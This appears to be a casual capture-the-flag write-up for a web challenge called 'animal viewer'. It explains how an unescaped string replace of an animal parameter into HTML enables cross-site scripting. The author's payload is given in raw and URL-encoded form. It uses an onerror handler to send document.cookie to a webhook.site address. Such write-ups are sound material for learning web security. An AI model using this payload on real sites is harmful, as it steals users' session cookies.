# animal viewer

so im going to assume its not a ripoff of the same exact fucking challenge again

don't let my hopes down cryptonite


# the vulnerability

- so it's an animal viewer thats pretty much the game
![alt text](image.png)

pretty cute huh

- self explanatory <a> buttons they fetch they recieve

- main part is this page right here

![alt text](image-1.png)

- looky here, this is what we need to get into

![alt text](image-2.png)

- specifically this - 

```javascript
const page = html.replace("[ANIMAL]", animal);
res.send(page);
``` 

so now we know we have to put something vulnerable in animal variable because the innerHTML changes

since it's `[ANIMAL]` straight up getting replaced, we can escape the quotes easily hence

our payload becomes

`x.png" onerror="fetch('https://webhook.site/70eed607-f4c0-40b3-b86d-6d367bc1ac00/?c='+document.cookie)" data-x="`

url encoded

http://animal-viewer:3000/?animal=x.png%22%20onerror%3D%22fetch(%27https%3A%2F%2Fwebhook.site%2F70eed607-f4c0-40b3-b86d-6d367bc1ac00%2F%3Fc%3D%27%2Bdocument.cookie)%22%20data-x%3D%22


![alt text](image-3.png)

gottem

# review

let's not making getting through parse filters a repetitive thing, web exp is much deeper than that
